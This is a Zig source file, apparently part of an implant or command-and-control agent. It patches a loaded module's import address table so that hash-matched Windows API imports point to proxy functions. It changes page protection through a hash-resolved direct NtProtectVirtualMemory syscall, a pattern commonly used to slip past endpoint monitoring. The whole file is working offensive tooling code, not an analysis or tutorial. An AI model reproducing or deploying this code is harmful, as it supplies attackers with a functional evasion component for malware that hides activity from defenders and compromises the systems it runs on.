const std = @import("std");
const common = @import("../common.zig");
const PE = @import("../definitions/PE.zig");
const hashes = @import("../definitions/HASHES.zig");
const syscalls = @import("../core/syscalls.zig");
const dbg = common.dbg;

pub const ProxyEntry = struct {
    func_hash: u32,
    proxy_addr: usize,
};

/// Patches the IAT of the specified module.
/// module_base: Base address of the module to patch (e.g., the Agent itself).
/// proxies: List of API hashes and their corresponding proxy function addresses.
pub fn patchModuleIAT(module_base: usize, proxies: []const ProxyEntry) !void {
    const dos = @as(*const PE.IMAGE_DOS_HEADER, @ptrFromInt(module_base));
    if (dos.e_magic != 0x5A4D) return error.InvalidDOSHeader;

    const nt = @as(*const PE.IMAGE_NT_HEADERS64, @ptrFromInt(module_base + @as(usize, @intCast(dos.e_lfanew))));
    if (nt.Signature != 0x00004550) return error.InvalidNTHeader;

    const import_dir_entry = nt.OptionalHeader.DataDirectory[1];
    if (import_dir_entry.VirtualAddress == 0) return; // No imports

    const import_desc = @as([*]PE.IMAGE_IMPORT_DESCRIPTOR, @ptrFromInt(module_base + import_dir_entry.VirtualAddress));

    var i: usize = 0;
    while (import_desc[i].Name != 0) : (i += 1) {
        // OriginalFirstThunk (ILT) contains the names/ordinals
        // FirstThunk (IAT) contains the actual addresses (after loading)
        const ilt = @as([*]PE.IMAGE_THUNK_DATA64, @ptrFromInt(module_base + import_desc[i].OriginalFirstThunk));
        const iat = @as([*]PE.IMAGE_THUNK_DATA64, @ptrFromInt(module_base + import_desc[i].FirstThunk));

        var j: usize = 0;
        while (ilt[j].u1.AddressOfData != 0) : (j += 1) {
            // Skip ordinal imports for now (Boku focuses on named imports usually)
            if (ilt[j].u1.Ordinal & PE.IMAGE_ORDINAL_FLAG64 != 0) continue;

            const import_by_name = @as(*const PE.IMAGE_IMPORT_BY_NAME, @ptrFromInt(module_base + @as(usize, @intCast(ilt[j].u1.AddressOfData))));
            const func_name = std.mem.span(@as([*:0]const u8, @ptrCast(&import_by_name.Name)));
            const func_hash = hashes.additiveHash(func_name);

            // Check if this function is in our proxy list
            for (proxies) |proxy| {
                if (proxy.func_hash == func_hash) {
                    dbg("[IAT] Found target API: {s} (0x{X}). Patching with 0x{X}...", .{ func_name, func_hash, proxy.proxy_addr });
                    try patchIATEntry(&iat[j], proxy.proxy_addr);
                    break;
                }
            }
        }
    }
}

fn patchIATEntry(entry: *PE.IMAGE_THUNK_DATA64, new_addr: usize) !void {
    var base_addr = @as(?*anyopaque, @ptrCast(entry));
    var region_size: usize = @sizeOf(usize);
    var old_prot: u32 = 0;

    // 1. Change memory protection to RW
    const p_status = syscalls.callSyscall(hashes.H_NTDLL, hashes.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF), // NtCurrentProcess
        &base_addr,
        &region_size,
        @as(u32, 0x04), // PAGE_READWRITE
        &old_prot,
    });

    if (p_status != 0) {
        dbg("[IAT] Failed to change memory protection for 0x{X}: 0x{X}", .{ @intFromPtr(entry), p_status });
        return error.ProtectFailed;
    }

    // 2. Overwrite the address
    entry.u1.Function = new_addr;

    // 3. Restore original protection
    const r_status = syscalls.callSyscall(hashes.H_NTDLL, hashes.H_NTPROTECTVIRTUALMEMORY, .{
        @as(usize, 0xFFFFFFFFFFFFFFFF),
        &base_addr,
        &region_size,
        old_prot,
        &old_prot,
    });
    if (r_status != 0) {
        dbg("[IAT] Failed to restore memory protection: 0x{X}", .{r_status});
    }
}
